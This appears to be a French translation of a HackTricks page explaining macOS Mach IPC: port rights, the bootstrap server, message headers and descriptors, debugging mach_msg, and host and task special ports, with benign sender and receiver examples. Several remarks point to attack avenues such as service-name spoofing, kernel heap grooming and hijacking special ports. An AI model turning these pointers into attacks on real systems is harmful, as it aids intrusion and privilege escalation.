# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Communication interprocessus

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Messagerie Mach via les ports

### <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Mach utilise les **tâches** comme **plus petite unité** de partage des ressources, et chaque tâche peut contenir **plusieurs threads**. Ces **tâches et threads correspondent un à un aux processus et threads POSIX**.

La communication entre les tâches s’effectue au moyen de la communication interprocessus (IPC) de Mach, qui utilise des canaux de communication unidirectionnels. **Les messages sont transférés entre des ports**, qui fonctionnent comme des **files de messages** gérées par le noyau.

Un **port** est l’élément **fondamental** de l’IPC Mach. Il peut être utilisé pour **envoyer des messages et en recevoir**.

Chaque processus possède une **table IPC**, dans laquelle on peut trouver les **ports Mach du processus**. Le nom d’un port Mach est en réalité un nombre (un pointeur vers l’objet du noyau).

Un processus peut également transmettre un nom de port accompagné de certains droits **à une autre tâche**, et le noyau fera apparaître cette entrée dans la **table IPC de l’autre tâche**.

### <span class="translation-source-anchor" id="port-rights"></span>Droits sur les ports

Les droits sur les ports, qui définissent les opérations qu’une tâche peut effectuer, sont essentiels à cette communication. Les **droits sur les ports** possibles sont les suivants ([définitions tirées d’ici](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)) :<sup>[[1]](#references)</sup>

- **Droit de réception**, qui permet de recevoir les messages envoyés au port. Les ports Mach sont des files MPSC (plusieurs producteurs, un seul consommateur), ce qui signifie qu’il ne peut y avoir **qu’un seul droit de réception par port** dans tout le système (contrairement aux pipes, pour lesquels plusieurs processus peuvent détenir des descripteurs de fichier vers l’extrémité de lecture d’un même pipe).
  - Une **tâche disposant du droit de réception** peut recevoir des messages et **créer des droits d’envoi**, ce qui lui permet d’envoyer des messages. À l’origine, seule la **tâche elle-même détient le droit de réception sur son por**t.
  - Si le détenteur du droit de réception **meurt** ou supprime ce droit, le **droit d’envoi devient inutilisable (nom mort).**
- **Droit d’envoi**, qui permet d’envoyer des messages au port.
  - Le droit d’envoi peut être **cloné** : une tâche qui détient un droit d’envoi peut cloner ce droit et **l’accorder à une troisième tâche**.
  - Notez que les **droits sur les ports** peuvent également être **transmis** par des messages Mach.
- **Droit d’envoi unique**, qui permet d’envoyer un message au port, puis disparaît.
  - Ce droit **ne peut pas** être **cloné**, mais il peut être **déplacé**.
- **Droit sur un ensemble de ports**, qui désigne un _ensemble de ports_ plutôt qu’un port unique. Retirer un message de la file d’un ensemble de ports revient à retirer un message de la file de l’un des ports qu’il contient. Les ensembles de ports permettent d’écouter plusieurs ports simultanément, un peu comme `select`/`poll`/`epoll`/`kqueue` sous Unix.
- **Nom mort**, qui n’est pas un véritable droit sur un port, mais simplement un espace réservé. Lorsqu’un port est détruit, tous les droits existants sur ce port deviennent des noms morts.

**Les tâches peuvent transférer des droits d’ENVOI à d’autres tâches**, leur permettant ainsi de renvoyer des messages. **Les droits d’ENVOI peuvent également être clonés : une tâche peut donc dupliquer un droit et l’accorder à une troisième tâche**. Ce mécanisme, associé à un processus intermédiaire appelé **serveur bootstrap**, permet une communication efficace entre les tâches.

### <span class="translation-source-anchor" id="file-ports"></span>Ports de fichiers

Les ports de fichiers permettent d’encapsuler des descripteurs de fichier dans des ports Mach (à l’aide de droits sur les ports Mach). Il est possible de créer un `fileport` à partir d’un descripteur de fichier donné avec `fileport_makeport`, et de créer un descripteur de fichier à partir d’un `fileport` avec `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Établissement d’une communication

Comme indiqué précédemment, il est possible de transmettre des droits au moyen de messages Mach. Cependant, vous **ne pouvez pas envoyer un droit sans déjà disposer d’un droit** permettant d’envoyer un message Mach. Comment la première communication est-elle donc établie ?

C’est là qu’intervient le **serveur bootstrap** (**launchd** sur Mac) : **tout le monde peut obtenir un droit d’ENVOI vers le serveur bootstrap** et peut donc lui demander un droit permettant d’envoyer un message à un autre processus :

1. La tâche **A** crée un **nouveau port** et obtient le **droit de RÉCEPTION** sur celui-ci.
2. La tâche **A**, qui détient le droit de RÉCEPTION, **génère un droit d’ENVOI pour ce port**.
3. La tâche **A** établit une **connexion** avec le **serveur bootstrap** et **lui transmet le droit d’ENVOI** pour le port qu’elle a créé au départ.
   - Rappelez-vous que n’importe qui peut obtenir un droit d’ENVOI vers le serveur bootstrap.
4. La tâche A envoie un message `bootstrap_register` au serveur bootstrap pour **associer le port donné à un nom** tel que `com.apple.taska`
5. La tâche **B** interagit avec le **serveur bootstrap** pour effectuer une **recherche du service** par son nom (`bootstrap_lookup`). Pour que le serveur bootstrap puisse répondre, la tâche B lui transmet, dans le message de recherche, un **droit d’ENVOI vers un port qu’elle a créé précédemment**. Si la recherche aboutit, le **serveur duplique le droit d’ENVOI** reçu de la tâche A et **le transmet à la tâche B**.
   - Rappelez-vous que n’importe qui peut obtenir un droit d’ENVOI vers le serveur bootstrap.
6. Grâce à ce droit d’ENVOI, **la tâche B** peut **envoyer** un **message** **à la tâche A**.
7. Pour une communication bidirectionnelle, la tâche **B** génère généralement un nouveau port avec un droit de **RÉCEPTION** et un droit d’**ENVOI**, puis accorde le **droit d’ENVOI à la tâche A** pour que celle-ci puisse envoyer des messages à la TÂCHE B (communication bidirectionnelle).

Le serveur bootstrap **ne peut pas authentifier** le nom de service revendiqué par une tâche. Cela signifie qu’une **tâche** pourrait **usurper l’identité de n’importe quelle tâche système**, par exemple en **revendiquant frauduleusement le nom d’un service d’autorisation**, puis en approuvant toutes les demandes.

Apple stocke donc les **noms des services fournis par le système** dans des fichiers de configuration sécurisés, situés dans des répertoires **protégés par SIP** : `/System/Library/LaunchDaemons` et `/System/Library/LaunchAgents`. Le **binaire associé est également stocké** avec chaque nom de service. Le serveur bootstrap crée et conserve un **droit de RÉCEPTION pour chacun de ces noms de service**.

Pour ces services prédéfinis, le **processus de recherche diffère légèrement**. Lorsqu’un nom de service est recherché, launchd démarre le service dynamiquement. Le nouveau déroulement est le suivant :

- La tâche **B** lance une **recherche** bootstrap pour un nom de service.
- **launchd** vérifie si la tâche est en cours d’exécution et, si ce n’est pas le cas, la **démarre**.
- La tâche **A** (le service) effectue un **check-in bootstrap** (`bootstrap_check_in()`). Le serveur **bootstrap** crée alors un droit d’ENVOI, le conserve et **transfère le droit de RÉCEPTION à la tâche A**.
- launchd duplique le **droit d’ENVOI et le transmet à la tâche B**.
- La tâche **B** génère un nouveau port avec un droit de **RÉCEPTION** et un droit d’**ENVOI**, puis accorde le **droit d’ENVOI à la tâche A** (le service) pour que celle-ci puisse envoyer des messages à la TÂCHE B (communication bidirectionnelle).

Toutefois, ce processus ne s’applique qu’aux tâches système prédéfinies. Les tâches non système fonctionnent toujours comme décrit initialement, ce qui pourrait permettre une usurpation d’identité.

> [!CAUTION]
> Par conséquent, launchd ne doit jamais planter, sinon tout le système plantera.

### <span class="translation-source-anchor" id="a-mach-message"></span>Un message Mach

[Vous trouverez plus d’informations ici](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

La fonction `mach_msg`, qui est essentiellement un appel système, sert à envoyer et à recevoir des messages Mach. La fonction exige que le message à envoyer soit fourni comme premier argument. Ce message doit commencer par une structure `mach_msg_header_t`, suivie du contenu du message proprement dit. La structure est définie comme suit :

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Les processus disposant d’un _**droit de réception**_ peuvent recevoir des messages sur un port Mach. À l’inverse, les **émetteurs** se voient accorder un _**droit d’envoi**_ ou un _**droit d’envoi unique**_. Le droit d’envoi unique permet exclusivement d’envoyer un seul message, après quoi il devient invalide.<sup>[[11]](#references)</sup>

Le champ initial **`msgh_bits`** est un ensemble de bits :

- Le premier bit (le plus significatif) sert à indiquer qu’un message est complexe (voir ci-dessous pour plus de détails).
- Les 3e et 4e bits sont utilisés par le noyau.
- Les **5 bits les moins significatifs du 2e octet** peuvent servir au **voucher** : un autre type de port permettant d’envoyer des combinaisons clé/valeur.
- Les **5 bits les moins significatifs du 3e octet** peuvent servir au **port local**.
- Les **5 bits les moins significatifs du 4e octet** peuvent servir au **port distant**.

Les types qui peuvent être spécifiés pour le voucher, le port local et le port distant sont les suivants (d’après [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)) :<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Par exemple, `MACH_MSG_TYPE_MAKE_SEND_ONCE` peut être utilisé pour **indiquer** qu’un **droit** **d’envoi unique** doit être dérivé et transféré pour ce port. On peut également spécifier `MACH_PORT_NULL` pour empêcher le destinataire de répondre.

Pour établir facilement une **communication bidirectionnelle**, un processus peut spécifier dans l’**en-tête du message** Mach un **port Mach** appelé _port de réponse_ (**`msgh_local_port`**), auquel le **destinataire** du message peut **envoyer une réponse**.

> [!TIP]
> Notez que ce type de communication bidirectionnelle est utilisé dans les messages XPC qui attendent une réponse (`xpc_connection_send_message_with_reply` et `xpc_connection_send_message_with_reply_sync`). Mais, **généralement, des ports distincts sont créés**, comme expliqué précédemment, pour établir la communication bidirectionnelle.

Les autres champs de l’en-tête du message sont :

- `msgh_size` : la taille du paquet entier.
- `msgh_remote_port` : le port sur lequel ce message est envoyé.
- `msgh_voucher_port` : les [vouchers Mach](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id` : l’identifiant de ce message, que le destinataire interprète.

> [!CAUTION]
> Notez que **les messages Mach sont envoyés via un `mach port`**, un canal de communication **à destinataire unique** et **à expéditeurs multiples** intégré au noyau Mach. **Plusieurs processus** peuvent **envoyer des messages** à un port Mach, mais, à tout moment, **un seul processus peut y lire** des messages.

Les messages se composent alors de l’en-tête **`mach_msg_header_t`**, suivi du **corps** et de la **bande-annonce** (le cas échéant), et peuvent accorder l’autorisation d’y répondre. Dans ces cas, le noyau doit simplement transmettre le message d’une tâche à l’autre.

Une **bande-annonce** est une **information ajoutée au message par le noyau** (elle ne peut pas être définie par l’utilisateur), qui peut être demandée lors de la réception du message avec les indicateurs `MACH_RCV_TRAILER_<trailer_opt>` (différentes informations peuvent être demandées).

#### <span class="translation-source-anchor" id="complex-messages"></span>Messages complexes

Il existe toutefois d’autres messages plus **complexes**, notamment ceux qui transmettent des droits supplémentaires sur des ports ou partagent de la mémoire, pour lesquels le noyau doit également transmettre ces objets au destinataire. Dans ces cas, le bit de poids fort du champ d’en-tête `msgh_bits` est activé.

Les descripteurs pouvant être transmis sont définis dans [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) :<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

En 32 bits, tous les descripteurs font 12 octets et le type de descripteur se trouve dans le 11e octet. En 64 bits, les tailles varient.

> [!CAUTION]
> Le noyau copie les descripteurs d’une tâche à l’autre, mais commence par **en créer une copie dans la mémoire du noyau**. Cette technique, appelée « Feng Shui », a été exploitée à plusieurs reprises pour amener le **noyau à copier des données dans sa mémoire**, en faisant en sorte qu’un processus s’envoie des descripteurs à lui-même. Le processus peut ensuite recevoir les messages (le noyau les libérera).
>
> Il est également possible d’**envoyer des droits sur des ports à un processus vulnérable** ; ces droits apparaîtront simplement dans le processus (même s’il ne les traite pas).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API des ports Mach

Notez que les ports sont associés à l’espace de noms de la tâche. Ainsi, pour créer ou rechercher un port, cet espace de noms est également interrogé (plus d’informations dans `mach/mach_port.h`) :<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`** : **Créer** un port.
  - `mach_port_allocate` peut également créer un **ensemble de ports** : un droit de réception sur un groupe de ports. Lorsqu’un message est reçu, le port dont il provient est indiqué.
- `mach_port_allocate_name` : Modifier le nom du port (un entier de 32 bits par défaut)
- `mach_port_names` : Obtenir les noms des ports d’une cible
- `mach_port_type` : Obtenir les droits d’une tâche sur un nom
- `mach_port_rename` : Renommer un port (comme dup2 pour les descripteurs de fichiers)
- `mach_port_allocate` : Allouer un nouveau RECEIVE, PORT_SET ou DEAD_NAME
- `mach_port_insert_right` : Créer un nouveau droit sur un port pour lequel vous disposez du droit RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`** : Fonctions utilisées pour **envoyer et recevoir des messages Mach**. La version overwrite permet de spécifier un tampon différent pour la réception des messages (l’autre version réutilise simplement le même tampon).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Débogage de mach_msg

Comme les fonctions **`mach_msg`** et **`mach_msg_overwrite`** servent à envoyer et à recevoir des messages, placer un point d’arrêt sur celles-ci permet d’inspecter les messages envoyés et reçus.

Par exemple, commencez à déboguer n’importe quelle application que vous pouvez déboguer : elle chargera **`libSystem.B` qui utilisera cette fonction**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Pour obtenir les arguments de **`mach_msg`**, examinez les registres. Voici les arguments (d’après [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)) :

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Récupérez les valeurs dans les registres :

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Inspectez l’en-tête du message en vérifiant le premier argument :

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Ce type de `mach_msg_bits_t` est très courant pour permettre une réponse.

### <span class="translation-source-anchor" id="enumerate-ports"></span>Énumérer les ports

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

Le **nom** est le nom attribué par défaut au port (remarquez qu’il est **croissant** dans les 3 premiers octets). L’**`ipc-object`** est l’**identifiant** unique **obfusqué** du port.\
Notez également que les ports disposant uniquement du droit **`send`** **permettent d’identifier leur propriétaire** (nom du port + pid).\
Notez aussi l’utilisation de **`+`** pour indiquer les **autres tâches connectées au même port**.

Il est également possible d’utiliser [**procesxp**](https://www.newosxbook.com/tools/procexp.html) pour voir aussi les **noms des services enregistrés** (avec SIP désactivé, car `com.apple.system-task-port` est nécessaire) :

```
procesp 1 ports
```

Vous pouvez installer cet outil sur iOS en le téléchargeant depuis [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Exemple de code

Notez comment l’**expéditeur** **alloue** un port, crée un **droit d’envoi** pour le nom `org.darlinghq.example` et l’envoie au **serveur bootstrap**, tandis que l’expéditeur a demandé le **droit d’envoi** associé à ce nom et l’a utilisé pour **envoyer un message**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Ports privilégiés

Certains ports spéciaux permettent à une tâche d’**effectuer certaines actions sensibles ou d’accéder à certaines données sensibles** lorsqu’elle dispose de droits **SEND** sur ces ports. Ces ports sont intéressants du point de vue d’un attaquant, à la fois en raison de leurs capacités et de la possibilité de **partager les droits SEND entre plusieurs tâches**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Ports spéciaux de l’hôte

Ces ports sont représentés par un numéro.

Les droits **SEND** peuvent être obtenus en appelant **`host_get_special_port`**, et les droits **RECEIVE** en appelant **`host_set_special_port`**. Toutefois, les deux appels nécessitent le port **`host_priv`**, auquel seul root peut accéder. De plus, par le passé, root pouvait appeler **`host_set_special_port`** et détourner n’importe quel port, ce qui permettait par exemple de contourner les signatures de code en détournant `HOST_KEXTD_PORT` (SIP empêche désormais cela).

Ils se divisent en 2 groupes : les **7 premiers ports appartiennent au noyau** ; le 1 est `HOST_PORT`, le 2 est `HOST_PRIV_PORT`, le 3 est `HOST_IO_MASTER_PORT` et le 7 est `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Ceux qui commencent **à partir du** numéro **8** **appartiennent à des démons système** et figurent parmi les déclarations de [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Port de l’hôte** : si un processus dispose du droit **SEND** sur ce port, il peut obtenir des **informations** sur le **système** en appelant ses routines, notamment :
  - `host_processor_info` : obtenir des informations sur le processeur
  - `host_info` : obtenir des informations sur l’hôte
  - `host_virtual_physical_table_info` : table des pages virtuelles/physiques (nécessite MACH_VMDEBUG)
  - `host_statistics` : obtenir des statistiques sur l’hôte
  - `mach_memory_info` : obtenir la disposition de la mémoire du noyau
- **Port privilégié de l’hôte** : un processus disposant du droit **SEND** sur ce port peut effectuer des **actions privilégiées**, comme afficher les données de démarrage ou tenter de charger une extension du noyau. Le **processus doit être root** pour obtenir cette permission.
  - De plus, pour appeler l’API **`kext_request`**, il faut disposer d’autres droits **`com.apple.private.kext*`**, qui ne sont accordés qu’aux binaires Apple.
  - Parmi les autres routines pouvant être appelées figurent :
    - `host_get_boot_info` : obtenir `machine_boot_info()`
    - `host_priv_statistics` : obtenir des statistiques privilégiées
    - `vm_allocate_cpm` : allouer de la mémoire physique contiguë
    - `host_processors` : droit d’envoi vers les processeurs de l’hôte
    - `mach_vm_wire` : rendre la mémoire résidente
  - Comme **root** peut accéder à cette permission, il pourrait appeler `host_set_[special/exception]_port[s]` pour **détourner des ports spéciaux ou des ports d’exception de l’hôte**.

Il est possible de **voir tous les ports spéciaux de l’hôte** en exécutant :

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>Ports spéciaux des tâches

Ces ports sont réservés à des services bien connus. Il est possible de les obtenir ou de les définir en appelant `task_[get/set]_special_port`. Ils sont définis dans `task_special_ports.h` :

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

D'après [ici](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html) :<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[droit d'envoi task-self] : Le port utilisé pour contrôler cette tâche. Il sert à envoyer des messages qui affectent la tâche. C'est le port renvoyé par **mach_task_self (voir Ports de tâche ci-dessous)**.
- **TASK_BOOTSTRAP_PORT**\[droit d'envoi bootstrap] : Le port bootstrap de la tâche. Il sert à envoyer des messages demandant le renvoi des ports d'autres services système.
- **TASK_HOST_NAME_PORT**\[droit d'envoi host-self] : Le port utilisé pour demander des informations sur l'hôte qui contient la tâche. C'est le port renvoyé par **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[droit d'envoi ledger] : Le port qui désigne la source dans laquelle cette tâche puise sa mémoire noyau câblée.
- **TASK_PAGED_LEDGER_PORT**\[droit d'envoi ledger] : Le port qui désigne la source dans laquelle cette tâche puise sa mémoire gérée par défaut.

### <span class="translation-source-anchor" id="task-ports"></span>Ports de tâche

À l'origine, Mach n'avait pas de « processus » : il avait des « tâches », plutôt considérées comme des conteneurs de threads. Lorsque Mach a été fusionné avec BSD, **chaque tâche a été associée à un processus BSD**. Ainsi, chaque processus BSD possède les éléments nécessaires pour être un processus, et chaque tâche Mach possède aussi son fonctionnement interne (à l'exception du pid 0, inexistant, qui est le `kernel_task`).

Deux fonctions liées à cela sont particulièrement intéressantes :<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)` : Obtenir un droit d'envoi sur le port de tâche de la tâche associée au `pid` spécifié et le donner à la `target_task_port` indiquée (généralement la tâche appelante, qui a utilisé `mach_task_self()`, mais il peut aussi s'agir d'un port d'envoi vers une autre tâche).
- `pid_for_task(task, &pid)` : À partir d'un droit d'envoi sur une tâche, déterminer à quel PID cette tâche est associée.

Pour effectuer des actions au sein de la tâche, celle-ci avait besoin d'un droit `SEND` sur elle-même en appelant `mach_task_self()` (qui utilise le `task_self_trap` (28)). Avec cette permission, une tâche peut effectuer plusieurs actions, notamment :

- `task_threads` : Obtenir un droit d'envoi sur tous les ports de tâche des threads de la tâche
- `task_info` : Obtenir des informations sur une tâche
- `task_suspend/resume` : Suspendre ou reprendre une tâche
- `task_[get/set]_special_port`
- `thread_create` : Créer un thread
- `task_[get/set]_state` : Contrôler l'état d'une tâche
